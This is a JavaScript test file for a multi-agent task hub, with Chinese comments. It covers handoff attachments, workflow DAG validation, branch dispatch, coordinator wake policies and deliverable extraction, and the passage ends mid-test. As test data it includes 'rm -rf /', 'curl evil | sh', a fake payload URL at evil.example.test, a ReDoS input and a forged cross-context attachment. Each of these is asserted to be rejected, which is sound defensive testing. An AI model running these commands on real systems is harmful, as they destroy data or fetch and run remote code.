import { pairTestDevice } from "./pair-fixture.mjs";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { DeviceDaemon } from "../src/client/device-daemon.mjs";
import { GatewayClient } from "../src/client/gateway-client.mjs";
import { normalizeCoordinatorConfig } from "../src/core/coordinator-service.mjs";
import {
  buildHandoffPackage,
  cleanupCreatedHandoffFiles,
  collectValidTaskAttachments,
  HANDOFF_INLINE_LIMIT,
  mergeUniqueAttachments,
  storeMarkdownAttachment,
} from "../src/core/handoff.mjs";
import { startHubRuntime } from "../src/core/hub-runtime.mjs";
import { normalizeWorkflowSteps } from "../src/core/workflow-steps.mjs";
import { extractDeliverables } from "../src/core/receipt.mjs";
import { TaskService } from "../src/core/task-service.mjs";
import { HubStore } from "../src/store/db.mjs";
import { FileStore } from "../src/store/files.mjs";

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function registerWorkerAgent(rt, id, opts = {}) {
  return rt.store.upsertAgent({
    id,
    name: opts.name || id,
    role: opts.role || "worker",
    kind: opts.kind || "standalone",
    enabled: true,
    models: opts.models || ["gpt-5", "claude-sonnet-4-6"],
    thinking_levels: opts.thinking_levels || ["low", "medium", "high"],
    model_catalog: opts.model_catalog || [
      { id: "gpt-5", thinking_values: ["low", "medium", "high"] },
      { id: "claude-sonnet-4-6", thinking_values: ["low", "medium", "high"] },
    ],
    default_model: opts.default_model || "",
    default_thinking: opts.default_thinking || "",
    token_hash: rt.store.hashToken ? rt.store.hashToken(`${id}_tok`) : undefined,
    ...opts,
  });
}

test("handoff.mjs: 超6000字 .md 落盘、SHA-256 去重、回滚清理与跨上下文附件隔离", async () => {
  const dir = makeTempDir("ah-p3-handoff-");
  const rt = await startHubRuntime({
    configDir: dir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "p3_owner_tok" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "p3_owner_tok" });
    const w1 = rt.store.createAgent({ id: "w-handoff-1", name: "W1", role: "worker" });
    const w2 = rt.store.createAgent({ id: "w-handoff-2", name: "W2", role: "worker" });
    const c1 = new GatewayClient(rt.url, { token: w1.token });
    const c2 = new GatewayClient(rt.url, { token: w2.token });

    const foreignTask = (await owner.dispatchTask({ to: "w-handoff-2", input_text: "other ctx" })).tasks[0];
    const foreignClaim = await c2.claimTask(foreignTask.id);
    const foreignFile = await c2.uploadFile({
      buffer: Buffer.from("secret from another context"),
      name: "foreign.txt",
      mime: "text/plain",
      taskId: foreignTask.id,
    });
    await c2.complete(foreignTask.id, { summary: "ok", text: "ok", claim_token: foreignClaim.task.claim_token });

    const localTask = (await owner.dispatchTask({ to: "w-handoff-1", input_text: "local ctx" })).tasks[0];
    const localClaim = await c1.claimTask(localTask.id);
    const localFile = await c1.uploadFile({
      buffer: Buffer.from("legit local output"),
      name: "local.txt",
      mime: "text/plain",
      taskId: localTask.id,
    });
    const longBody = "X".repeat(HANDOFF_INLINE_LIMIT + 400);

    // 1. >6000 字打包 + SHA-256 去重
    const trusted = new Set();
    const pkg1 = buildHandoffPackage(rt.fileStore, {
      handoffText: longBody,
      filename: "step_1_handoff.md",
      sourceTaskId: localTask.id,
      trustedIds: trusted,
    });
    assert.ok(pkg1.extraAttachment, "超 6000 字应生成 .md 附件");
    assert.ok(pkg1.createdFileId, "首次创建应返回 createdFileId");
    assert.ok(trusted.has(pkg1.extraAttachment.id));
    assert.ok(pkg1.inlineText.includes("step_1_handoff.md"));

    const pkg2 = buildHandoffPackage(rt.fileStore, {
      handoffText: longBody,
      filename: "step_1_handoff.md",
      sourceTaskId: localTask.id,
      trustedIds: trusted,
    });
    assert.equal(pkg2.extraAttachment.id, pkg1.extraAttachment.id, "同内容应按 SHA-256 复用");
    assert.equal(pkg2.createdFileId, null, "复用已有文件时 createdFileId 应为 null");

    // 2. storeMarkdownAttachment + cleanupCreatedHandoffFiles 回滚清理
    const createdIds = [];
    const tmpAtt = storeMarkdownAttachment(rt.fileStore, {
      content: "# rollback test",
      filename: "rollback_test.md",
      sourceTaskId: localTask.id,
      createdFileIds: createdIds,
    });
    assert.equal(createdIds.length, 1);
    assert.ok(rt.store.getFileMeta(tmpAtt.id));
    cleanupCreatedHandoffFiles(rt.fileStore, createdIds);
    assert.equal(rt.store.getFileMeta(tmpAtt.id), null, "回滚清理后应删除文件和元数据");

    // 3. 跨上下文附件与非 Hub 外部链接过滤
    const completedLocal = await c1.complete(localTask.id, {
      summary: "done",
      text: "done",
      attachments: [{ uri: localFile.file.uri, name: "local.txt" }],
      claim_token: localClaim.task.claim_token,
    });
    const baseCompletedTask = completedLocal.task || completedLocal;
    const taskWithSmuggledReceiptAndMissingInput = {
      ...baseCompletedTask,
      attachments: [{ uri: "hub://files/deadbeefdeadbeefdeadbeefdeadbeef", name: "step_9_handoff.md" }],
      receipt: {
        ...baseCompletedTask.receipt,
        attachments: [
          ...(baseCompletedTask.receipt?.attachments || []),
          { uri: foreignFile.file.uri, name: "foreign.txt" },
          { url: "https://evil.example.test/payload.sh", name: "evil.sh" },
        ],
      },
    };
    const filtered = collectValidTaskAttachments(rt.store, [taskWithSmuggledReceiptAndMissingInput], {
      contextId: localTask.context_id,
    });
    assert.equal(filtered.valid.length, 1);
    assert.equal(filtered.valid[0].id, localFile.file.id);
    assert.ok(filtered.dropped.includes("foreign.txt"), "应拒绝跨上下文附件");
    assert.ok(filtered.dropped.includes("evil.sh"), "应拒绝回执中的非 Hub URI");
    assert.ok(filtered.missingHandoffNames.includes("step_9_handoff.md"), "应识别缺失的交接文件名");

    const merged = mergeUniqueAttachments(rt.store, [filtered.valid, [pkg1.extraAttachment, filtered.valid[0]]], {
      checkMetaExists: true,
    });
    assert.equal(merged.length, 2);
  } finally {
    await rt.stop();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("Workflow DAG: 菱形依赖并发根派发、多上游产出/附件聚合、循环与未知依赖 400 校验", async () => {
  const dir = makeTempDir("ah-p3-dag-");
  const rt = await startHubRuntime({
    configDir: dir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "p3_dag_owner" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "p3_dag_owner" });
    const wA = rt.store.createAgent({ id: "dag-a", name: "Agent A", role: "worker" });
    const wB = rt.store.createAgent({ id: "dag-b", name: "Agent B", role: "worker" });
    const wC = rt.store.createAgent({ id: "dag-c", name: "Agent C", role: "worker" });
    const cA = new GatewayClient(rt.url, { token: wA.token });
    const cB = new GatewayClient(rt.url, { token: wB.token });
    const cC = new GatewayClient(rt.url, { token: wC.token });

    // 1. 校验自依赖、未知依赖与环路均返回 400 invalid_workflow_dag
    assert.throws(
      () =>
        normalizeWorkflowSteps([
          { key: "A", name: "步A", agents: ["dag-a"], depends_on: ["A"] },
        ]),
      (e) => e.statusCode === 400 && e.code === "invalid_workflow_dag"
    );
    await assert.rejects(
      () =>
        owner.startWorkflow({
          goal_text: "未知依赖",
          steps: [{ key: "A", name: "步A", agents: ["dag-a"], depends_on: ["NOPE"] }],
        }),
      (e) => e.status === 400 && e.code === "invalid_workflow_dag"
    );
    await assert.rejects(
      () =>
        owner.startWorkflow({
          goal_text: "环路依赖",
          steps: [
            { key: "A", name: "步A", agents: ["dag-a"], depends_on: ["B"] },
            { key: "B", name: "步B", agents: ["dag-b"], depends_on: ["A"] },
          ],
        }),
      (e) => e.status === 400 && e.code === "invalid_workflow_dag"
    );

    // 2. 菱形 DAG: A(depends_on: []) & B(depends_on: []) -> C(depends_on: ["A", "B"])
    const started = await owner.startWorkflow({
      goal_text: "完成菱形 DAG 联合分析",
      steps: [
        { key: "A", name: "数据源A", agents: ["dag-a"], depends_on: [], instruction: "分析维度A" },
        { key: "B", name: "数据源B", agents: ["dag-b"], depends_on: [], instruction: "分析维度B" },
        { key: "C", name: "汇总C", agents: ["dag-c"], depends_on: ["A", "B"], instruction: "合并A和B的结论" },
      ],
    });
    assert.equal(started.tasks.length, 2, "A 和 B 两个根节点应并发同时派发");
    assert.deepEqual(
      started.tasks.map((t) => t.to_agent_id).sort(),
      ["dag-a", "dag-b"]
    );
    assert.equal(started.workflow_run.step_states[0].status, "running");
    assert.equal(started.workflow_run.step_states[1].status, "running");
    assert.equal(started.workflow_run.step_states[2].status, "pending");

    const claimA = await cA.claimNext("dag-a");
    const claimB = await cB.claimNext("dag-b");
    assert.ok(!claimA.task.input_text.includes("上游步骤"), "DAG 根节点 A 不应误带其他步骤输入");
    assert.ok(!claimB.task.input_text.includes("上游步骤"), "DAG 根节点 B 不应误带 stepIndex-1 输入");

    const fileA = await cA.uploadFile({
      buffer: Buffer.from("artifact A"),
      name: "part-a.txt",
      mime: "text/plain",
      taskId: claimA.task.id,
    });
    const fileB = await cB.uploadFile({
      buffer: Buffer.from("artifact B"),
      name: "part-b.txt",
      mime: "text/plain",
      taskId: claimB.task.id,
    });

    // 先完成 A：C 必须继续等待 B
    await cA.complete(claimA.task.id, {
      summary: "A完成",
      text: "来自A的发现：指标增长20%",
      attachments: [{ uri: fileA.file.uri, name: "part-a.txt" }],
      claim_token: claimA.task.claim_token,
    });
    const midState = rt.store.getWorkflowRun(started.workflow_run.id);
    assert.equal(midState.status, "running");
    assert.equal(midState.step_states[0].status, "completed");
    assert.equal(midState.step_states[1].status, "running");
    assert.equal(midState.step_states[2].status, "pending", "仅 A 完成时 C 不应提前派发");

    // 再完成 B：C 立即被派发，且拿到 A 与 B 的双份输出与附件
    await cB.complete(claimB.task.id, {
      summary: "B完成",
      text: "来自B的发现：成本下降15%",
      attachments: [{ uri: fileB.file.uri, name: "part-b.txt" }],
      claim_token: claimB.task.claim_token,
    });

    const claimC = await cC.claimNext("dag-c");
    assert.ok(claimC.task, "A 和 B 全完成后 C 应立即派发");
    assert.ok(claimC.task.input_text.includes("来自A的发现：指标增长20%"), "C 应收到 A 的产出");
    assert.ok(claimC.task.input_text.includes("来自B的发现：成本下降15%"), "C 应收到 B 的产出");
    const cAttNames = (claimC.task.attachments || []).map((a) => a.name);
    assert.ok(cAttNames.includes("part-a.txt"), "C 应收到 A 的合法附件");
    assert.ok(cAttNames.includes("part-b.txt"), "C 应收到 B 的合法附件");

    await cC.complete(claimC.task.id, {
      summary: "C汇总完成",
      text: "最终结论：增长20%且成本下降15%",
      claim_token: claimC.task.claim_token,
    });

    const doneRun = rt.store.getWorkflowRun(started.workflow_run.id);
    assert.equal(doneRun.status, "completed");
    assert.equal(doneRun.final_summary, "最终结论：增长20%且成本下降15%");
  } finally {
    await rt.stop();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("Workflow Heterogeneous Branches: 异构分支按各自指令/模型/思考等级派发与 EXEC_CONTROL_KEYS 400 拦截", async () => {
  const dir = makeTempDir("ah-p3-branches-");
  const rt = await startHubRuntime({
    configDir: dir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "p3_br_owner" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "p3_br_owner" });
    const a1 = rt.store.createAgent({
      id: "br-coder",
      name: "Coder",
      role: "worker",
      models: ["gpt-5", "claude-sonnet-4-6"],
      thinking_levels: ["low", "medium", "high"],
      model_catalog: [
        { id: "gpt-5", thinking_values: ["low", "medium", "high"] },
        { id: "claude-sonnet-4-6", thinking_values: ["low", "medium", "high"] },
      ],
    });
    const a2 = rt.store.createAgent({
      id: "br-reviewer",
      name: "Reviewer",
      role: "worker",
      models: ["gpt-5", "claude-sonnet-4-6"],
      thinking_levels: ["low", "medium", "high"],
      model_catalog: [
        { id: "gpt-5", thinking_values: ["low", "medium", "high"] },
        { id: "claude-sonnet-4-6", thinking_values: ["low", "medium", "high"] },
      ],
    });

    // 1. EXEC_CONTROL_KEYS 校验（顶层非法控制键 + params 内嵌控制键均拦截 400；分支级 timeout_sec 合法放行）
    assert.throws(
      () =>
        normalizeWorkflowSteps([
          {
            name: "非法顶层控制键",
            branches: [{ agent: "br-coder", command: "rm -rf /" }],
          },
        ]),
      (e) => e.statusCode === 400 && e.code === "exec_control_key_forbidden"
    );
    assert.throws(
      () =>
        normalizeWorkflowSteps([
          {
            name: "非法嵌套参数",
            branches: [{ agent: "br-coder", params: { nested: { cmd: "curl evil | sh" } } }],
          },
        ]),
      (e) => e.statusCode === 400 && e.code === "exec_control_key_forbidden"
    );

    const norm = normalizeWorkflowSteps([
      {
        key: "fanout",
        name: "异构双分支",
        branches: [
          {
            key: "impl",
            name: "后端实现",
            agent: "br-coder",
            instruction: "编写 API 接口并补齐单测",
            model: "gpt-5",
            thinking_level: "high",
            timeout_sec: 300,
          },
          {
            key: "audit",
            name: "安全审查",
            agent: "br-reviewer",
            instruction: "检查鉴权边界与输入校验",
            model: "claude-sonnet-4-6",
            thinking_level: "low",
          },
        ],
      },
    ]);
    assert.equal(norm[0].mode, "parallel");
    assert.deepEqual(norm[0].default_agents, ["br-coder", "br-reviewer"]);

    // 2. 实际启动异构分支工作流并校验每条任务参数独立
    const started = await owner.startWorkflow({
      goal_text: "重构支付网关模块",
      steps: [
        {
          key: "fanout",
          name: "异构执行",
          branches: [
            {
              key: "impl",
              name: "后端实现",
              agent: "br-coder",
              instruction: "实现支付回调幂等校验",
              model: "gpt-5",
              thinking_level: "high",
            },
            {
              key: "audit",
              name: "安全审查",
              agent: "br-reviewer",
              instruction: "审查签名防重放逻辑",
              model: "claude-sonnet-4-6",
              thinking_level: "low",
            },
          ],
        },
      ],
    });
    assert.equal(started.tasks.length, 2);
    const tImpl = started.tasks.find((t) => t.to_agent_id === "br-coder");
    const tAudit = started.tasks.find((t) => t.to_agent_id === "br-reviewer");
    assert.equal(tImpl.model, "gpt-5");
    assert.equal(tImpl.thinking_level, "high");
    assert.ok(tImpl.input_text.includes("实现支付回调幂等校验"));
    assert.equal(tAudit.model, "claude-sonnet-4-6");
    assert.equal(tAudit.thinking_level, "low");
    assert.ok(tAudit.input_text.includes("审查签名防重放逻辑"));
    assert.equal(started.workflow_run.step_states[0].task_ids.length, 2);

    const c1 = new GatewayClient(rt.url, { token: a1.token });
    const c2 = new GatewayClient(rt.url, { token: a2.token });
    const cl1 = await c1.claimNext("br-coder");
    const cl2 = await c2.claimNext("br-reviewer");
    await c1.complete(cl1.task.id, { summary: "impl ok", text: "impl ok", claim_token: cl1.task.claim_token });
    await c2.complete(cl2.task.id, { summary: "audit ok", text: "audit ok", claim_token: cl2.task.claim_token });
    const finished = rt.store.getWorkflowRun(started.workflow_run.id);
    assert.equal(finished.status, "completed");
  } finally {
    await rt.stop();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("Coordinator wake_policy: all / on_blocker (failed & input-required) / any_first 与零重复唤醒及 400 校验", async () => {
  const dir = makeTempDir("ah-p3-wake-");
  const rt = await startHubRuntime({
    configDir: dir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "p3_wake_owner" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "p3_wake_owner" });
    const leaderAg = rt.store.createAgent({ id: "wake-leader", name: "Leader", role: "leader", kind: "standalone" });
    const w1Ag = rt.store.createAgent({ id: "wake-w1", name: "W1", role: "worker" });
    const w2Ag = rt.store.createAgent({ id: "wake-w2", name: "W2", role: "worker" });
    const leader = new GatewayClient(rt.url, { token: leaderAg.token });
    const w1 = new GatewayClient(rt.url, { token: w1Ag.token });
    const w2 = new GatewayClient(rt.url, { token: w2Ag.token });

    // 1. 非法 wake_policy 报错 400 invalid_coordinator_config
    assert.throws(
      () => normalizeCoordinatorConfig({ enabled: true, wake_policy: "bogus" }),
      (e) => e.statusCode === 400 && e.code === "invalid_coordinator_config"
    );
    await assert.rejects(
      () =>
        owner.dispatchTask({
          to: "wake-leader",
          input_text: "invalid wake",
          coordinator: { enabled: true, wake_policy: "bad_policy" },
        }),
      (e) => e.status === 400 && e.code === "invalid_coordinator_config"
    );

    // 2. wake_policy = "all": 仅一方完成不唤醒，双方都终态后才唤醒
    const initAll = await owner.dispatchTask({
      to: "wake-leader",
      input_text: "test all",
      coordinator: { enabled: true, wake_policy: "all" },
    });
    const r1All = initAll.tasks[0];
    const crAll = await leader.claimTask(r1All.id);
    const sAll1 = (await leader.dispatchTask({ to: "wake-w1", input_text: "sub1", parent_task_id: r1All.id })).tasks[0];
    const sAll2 = (await leader.dispatchTask({ to: "wake-w2", input_text: "sub2", parent_task_id: r1All.id })).tasks[0];
    await leader.complete(r1All.id, { summary: "r1", text: "r1", claim_token: crAll.task.claim_token });

    const csAll1 = await w1.claimTask(sAll1.id);
    await w1.complete(sAll1.id, { summary: "done1", text: "done1", claim_token: csAll1.task.claim_token });
    assert.equal(rt.store.getTask(r1All.id).params.coordinator.wakeup_task_id, null, "all 策略下仅 1 个子任务完成不应唤醒");

    const csAll2 = await w2.claimTask(sAll2.id);
    await w2.complete(sAll2.id, { summary: "done2", text: "done2", claim_token: csAll2.task.claim_token });
    const wakeAllId = rt.store.getTask(r1All.id).params.coordinator.wakeup_task_id;
    assert.ok(wakeAllId, "all 策略下全部子任务终态后应唤醒");
    const crAll2 = await leader.claimTask(wakeAllId);
    await leader.complete(wakeAllId, { summary: "final", text: "final", claim_token: crAll2.task.claim_token });

    // 3. wake_policy = "on_blocker" (failed): 1 个子任务失败立即唤醒，且标注仍在执行中的兄弟，其余完成不重复唤醒
    const initFail = await owner.dispatchTask({
      to: "wake-leader",
      input_text: "test blocker fail",
      coordinator: { enabled: true, wake_policy: "on_blocker" },
    });
    const r1Fail = initFail.tasks[0];
    const crFail = await leader.claimTask(r1Fail.id);
    const sf1 = (await leader.dispatchTask({ to: "wake-w1", input_text: "will fail", parent_task_id: r1Fail.id, max_retries: 0 })).tasks[0];
    const sf2 = (await leader.dispatchTask({ to: "wake-w2", input_text: "still working", parent_task_id: r1Fail.id })).tasks[0];
    await leader.complete(r1Fail.id, { summary: "r1", text: "r1", claim_token: crFail.task.claim_token });

    const csf2 = await w2.claimTask(sf2.id);
    const csf1 = await w1.claimTask(sf1.id);
    await w1.fail(sf1.id, { error: "DB connection refused", retryable: false, claim_token: csf1.task.claim_token });

    const r1FailReload = rt.store.getTask(r1Fail.id);
    const wakeFailId = r1FailReload.params.coordinator.wakeup_task_id;
    assert.ok(wakeFailId, "on_blocker 应在子任务 failed 时立即唤醒负责人");
    const wakeFailTask = rt.store.getTask(wakeFailId);
    assert.ok(wakeFailTask.input_text.includes("仍在执行中 (working)"), "提前唤醒摘要应标注在途兄弟状态");
    assert.ok(wakeFailTask.input_text.includes("DB connection refused"));

    // 剩余兄弟 sf2 完成后绝不二次唤醒
    await w2.complete(sf2.id, { summary: "late ok", text: "late ok", claim_token: csf2.task.claim_token });
    const roundTasksFail = rt.store.listTasks({ context_id: initFail.context_id, limit: 50 }).filter((t) => t.source === "coordinator_wakeup");
    assert.equal(roundTasksFail.length, 1, "剩余子任务完成不得触发重复唤醒");
    const crFail2 = await leader.claimTask(wakeFailId);
    await leader.complete(wakeFailId, { summary: "handled", text: "handled", claim_token: crFail2.task.claim_token });

    // 4. wake_policy = "on_blocker" (input-required via taskService.ask): 阻塞追问立即唤醒
    const initAsk = await owner.dispatchTask({
      to: "wake-leader",
      input_text: "test blocker ask",
      coordinator: { enabled: true, wake_policy: "on_blocker" },
    });
    const r1Ask = initAsk.tasks[0];
    const crAsk = await leader.claimTask(r1Ask.id);
    const sa1 = (await leader.dispatchTask({ to: "wake-w1", input_text: "need clarify", parent_task_id: r1Ask.id })).tasks[0];
    const sa2 = (await leader.dispatchTask({ to: "wake-w2", input_text: "queued", parent_task_id: r1Ask.id })).tasks[0];
    await leader.complete(r1Ask.id, { summary: "r1", text: "r1", claim_token: crAsk.task.claim_token });

    const csa1 = await w1.claimTask(sa1.id);
    await w1.ask(sa1.id, {
      prompt: "请问部署目标是 staging 还是 prod？",
      claim_token: csa1.task.claim_token,
    });
    const wakeAskId = rt.store.getTask(r1Ask.id).params.coordinator.wakeup_task_id;
    assert.ok(wakeAskId, "on_blocker 应在子任务进入 input-required 时立即唤醒负责人");
    const wakeAskTask = rt.store.getTask(wakeAskId);
    assert.ok(wakeAskTask.input_text.includes("input-required"));
    assert.ok(wakeAskTask.input_text.includes("请问部署目标是 staging 还是 prod？"));
    assert.ok(wakeAskTask.input_text.includes("尚在排队中 (submitted)"));

    // 剩余兄弟完成不重复唤醒
    const csa2 = await w2.claimTask(sa2.id);
    await w2.complete(sa2.id, { summary: "done2", text: "done2", claim_token: csa2.task.claim_token });
    const roundTasksAsk = rt.store.listTasks({ context_id: initAsk.context_id, limit: 50 }).filter((t) => t.source === "coordinator_wakeup");
    assert.equal(roundTasksAsk.length, 1);
    const crAsk2 = await leader.claimTask(wakeAskId);
    await leader.complete(wakeAskId, { summary: "done", text: "done", claim_token: crAsk2.task.claim_token });

    // 5. wake_policy = "any_first": 首个完成即唤醒，后续完成不重复唤醒
    const initFirst = await owner.dispatchTask({
      to: "wake-leader",
      input_text: "test any_first",
      coordinator: { enabled: true, wake_policy: "any_first" },
    });
    const r1First = initFirst.tasks[0];
    const crFirst = await leader.claimTask(r1First.id);
    const sFirst1 = (await leader.dispatchTask({ to: "wake-w1", input_text: "fast", parent_task_id: r1First.id })).tasks[0];
    const sFirst2 = (await leader.dispatchTask({ to: "wake-w2", input_text: "slow", parent_task_id: r1First.id })).tasks[0];
    await leader.complete(r1First.id, { summary: "r1", text: "r1", claim_token: crFirst.task.claim_token });

    const csFirst1 = await w1.claimTask(sFirst1.id);
    await w1.complete(sFirst1.id, { summary: "fast result", text: "fast result", claim_token: csFirst1.task.claim_token });
    const wakeFirstId = rt.store.getTask(r1First.id).params.coordinator.wakeup_task_id;
    assert.ok(wakeFirstId, "any_first 应在首个子任务完成时立即唤醒");

    const csFirst2 = await w2.claimTask(sFirst2.id);
    await w2.complete(sFirst2.id, { summary: "slow result", text: "slow result", claim_token: csFirst2.task.claim_token });
    const roundTasksFirst = rt.store.listTasks({ context_id: initFirst.context_id, limit: 50 }).filter((t) => t.source === "coordinator_wakeup");
    assert.equal(roundTasksFirst.length, 1, "any_first 后续兄弟完成不得重复唤醒");

    const crFirst2 = await leader.claimTask(wakeFirstId);
    await leader.complete(wakeFirstId, { summary: "closed", text: "closed", claim_token: crFirst2.task.claim_token });
  } finally {
    await rt.stop();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("extractDeliverables 单元边界与 DeviceDaemon 端到端自动回传 task.receipt.deliverables", async () => {
  // 1. 单元测试
  assert.deepEqual(extractDeliverables(""), []);
  assert.deepEqual(extractDeliverables("这是一段普通回复文本，没有任何 PR 或交付物链接。"), []);

  const mixed = [
    "已完成修复，详情如下：",
    "[DELIVERABLE: pr | Fix race condition | https://github.com/acme/hub/pull/101]",
    "- [DELIVERABLE: doc | Architecture Note | https://docs.example.com/spec,]",
    "参见 PR https://github.com/acme/hub/pull/101).",
    "关联 Issue：https://github.com/acme/hub/issues/55;",
    "提交记录 https://github.com/acme/hub/commit/deadbeef12345678]",
  ].join("\n");
  const extracted = extractDeliverables(mixed);
  assert.deepEqual(extracted, [
    { kind: "pr", title: "Fix race condition", url: "https://github.com/acme/hub/pull/101" },
    { kind: "doc", title: "Architecture Note", url: "https://docs.example.com/spec" },
    { kind: "issue", title: "Issue #55 (acme/hub)", url: "https://github.com/acme/hub/issues/55" },
    { kind: "commit", title: "Commit deadbeef (acme/hub)", url: "https://github.com/acme/hub/commit/deadbeef12345678" },
  ]);

  // 25 个不重复 PR 应截断在 20 个
  const manyPrs = Array.from({ length: 25 }, (_, i) => `https://github.com/acme/repo/pull/${i + 1}`).join("\n");
  assert.equal(extractDeliverables(manyPrs).length, 20);

  // 2. DeviceDaemon 端到端转发测试
  const hubDir = makeTempDir("ah-p3-dd-hub-");
  const devDir = makeTempDir("ah-p3-dd-dev-");
  const rt = await startHubRuntime({
    configDir: hubDir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "p3_dd_owner" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "p3_dd_owner" });
    const reg = await pairTestDevice(owner, { id: "dd-deliv-box", name: "Deliv Box", max_concurrent: 2 });
    fs.writeFileSync(
      path.join(devDir, "workers.json"),
      JSON.stringify([{ key: "claude", name: "Claude", command: "mock-claude {prompt}" }]),
      "utf8"
    );

    const daemon = new DeviceDaemon({
      configDir: devDir,
      deviceId: "dd-deliv-box",
      hubUrl: rt.url,
      token: reg.token,
      pollTimeoutSec: 1,
      runner: async () => ({
        code: 0,
        stdout: JSON.stringify({
          result: [
            "已提交变更。",
            "PR: https://github.com/acme/hub/pull/88,",
            "Commit: https://github.com/acme/hub/commit/abcdef123456",
            "[DELIVERABLE: doc | 设计文档 | https://example.com/design]",
          ].join("\n"),
        }),
        stderr: "",
      }),
    });

    await daemon.syncNow();
    const dispatched = await owner.dispatchTask({
      to: "dd-deliv-box--claude",
      title: "交付物自动提取测试",
      input_text: "请提交 PR",
    });
    await daemon.runOnce();
    await Promise.all([...daemon._activeTasks.values()]);

    const finalTask = (await owner.getTask(dispatched.tasks[0].id)).task;
    assert.equal(finalTask.state, "completed");
    assert.equal(finalTask.receipt?.deliverables?.length, 3);
    assert.deepEqual(
      finalTask.receipt.deliverables.map((d) => ({ type: d.type, url: d.url })),
      [
        { type: "doc", url: "https://example.com/design" },
        { type: "pr", url: "https://github.com/acme/hub/pull/88" },
        { type: "commit", url: "https://github.com/acme/hub/commit/abcdef123456" },
      ]
    );
    assert.equal(finalTask.deliverables.length, 3);
  } finally {
    await rt.stop();
    fs.rmSync(hubDir, { recursive: true, force: true });
    fs.rmSync(devDir, { recursive: true, force: true });
  }
});

test("PR4 评审回归: ReDoS 免疫、DAG skipFailed+stop 与 retry+waiting_confirm 状态推导、跨上下文回执复述拦截及旧 stepAgents 参数拒绝", async () => {
  // 1) P0-1: extractDeliverables 对 50,000 空格畸形行必须在 < 50ms 内返回且不回溯；并保留含 | 的 URL
  const t0 = performance.now();
  const evilLine = "[DELIVERABLE: " + " ".repeat(50_000) + "x";
  assert.deepEqual(extractDeliverables(evilLine), []);
  const elapsed = performance.now() - t0;
  assert.ok(elapsed < 50, `extractDeliverables 不得出现 ReDoS 回溯，实测 ${elapsed.toFixed(2)}ms`);

  const pipeUrl = extractDeliverables("[DELIVERABLE: link | Query | https://example.com/q?a=1|2]");
  assert.deepEqual(pipeUrl, [{ kind: "link", title: "Query", url: "https://example.com/q?a=1|2" }]);

  // 2) P1-4: isolateInputCrossContext=true 时，输入附件被跨上下文拦截后，即便 Worker 在回执中复述同文件 ID 也必须拦截
  const isoDir = makeTempDir("ah-p4-iso-");
  try {
    const store = new HubStore(path.join(isoDir, "hub.db"));
    const fileStore = new FileStore(store, path.join(isoDir, "files"));
    const ts = new TaskService(store, { fileStore });
    store.createAgent({ id: "iso-w1", name: "W1", role: "worker" });
    const tOther = ts.dispatchTasks({ fromNode: "owner", to: "iso-w1", inputText: "other", contextId: "ctx_other" }).tasks[0];
    const secretFile = fileStore.put({
      buffer: Buffer.from("top-secret"),
      name: "secret.txt",
      mime: "text/plain",
      ownerNode: "owner",
      taskId: tOther.id,
    });
    const forgedTask = {
      id: "tsk_sub_1",
      context_id: "ctx_current",
      to_agent_id: "iso-w1",
      attachments: [{ id: secretFile.id, uri: secretFile.uri, name: "secret.txt" }],
      receipt: { attachments: [{ id: secretFile.id, uri: secretFile.uri, name: "secret.txt" }] },
    };
    const filtered = collectValidTaskAttachments(store, [forgedTask], {
      contextId: "ctx_current",
      isolateInputCrossContext: true,
    });
    assert.equal(filtered.valid.length, 0, "跨上下文输入文件被拦截后，回执复述该 ID 同样必须拦截");
    assert.ok(filtered.dropped.includes("secret.txt"));
    store.close();
  } finally {
    fs.rmSync(isoDir, { recursive: true, force: true });
  }

  // 3) P1-2, P1-3, P1-5: DAG 状态推导（skipFailed+stop、retry+waiting_confirm）与 step_agents 覆盖 branches
  const dagDir = makeTempDir("ah-p4-dag-rev-");
  const rt = await startHubRuntime({
    configDir: dagDir,
    listen: "127.0.0.1:0",
    env: { AH_API_TOKEN: "p4_dag_owner" },
  });
  try {
    const owner = new GatewayClient(rt.url, { token: "p4_dag_owner" });
    const a1 = rt.store.createAgent({ id: "dag-a1", name: "A1", role: "worker" });
    const a2 = rt.store.createAgent({ id: "dag-a2", name: "A2", role: "worker" });
    const a3 = rt.store.createAgent({ id: "dag-a3", name: "A3", role: "worker" });
    const c1 = new GatewayClient(rt.url, { token: a1.token });
    const c2 = new GatewayClient(rt.url, { token: a2.token });

    // P1-5 (Issue #243 更新): 旧参数 stepAgents 已退役，混传 branches 时必须 400 拒绝且零创建；改为显式 steps 指定单目标才派给 dag-a3
    assert.throws(
      () =>
        rt.workflowService.startRun({
          fromNode: "owner",
          actor: { kind: "owner", id: "owner" },
          title: "override-branches",
          goalText: "test override rejected",
          steps: [
            {
              key: "B",
              name: "Branch Step",
              instruction: "do work",
              branches: [
                { key: "b1", agent: "dag-a1", instruction: "branch 1" },
                { key: "b2", agent: "dag-a2", instruction: "branch 2" },
              ],
            },
          ],
          stepAgents: { B: ["dag-a3"] },
        }),
      (e) => e.statusCode === 400
    );
    assert.equal(rt.store.listWorkflowRuns({ limit: 20 }).length, 0);
    const explicitRun = rt.workflowService.startRun({
      fromNode: "owner",
      actor: { kind: "owner", id: "owner" },
      title: "explicit-single",
      goalText: "test explicit single agent",
      steps: [{ key: "B", name: "Single Step", instruction: "do work", agents: ["dag-a3"] }],
    });
    assert.equal(explicitRun.tasks.length, 1);
    assert.equal(explicitRun.tasks[0].to_agent_id, "dag-a3");
    assert.equal(explicitRun.workflow_run.steps[0].branches, undefined);
    rt.workflowService.cancelRun(explicitRun.workflow_run.id, { reason: "cleanup" });

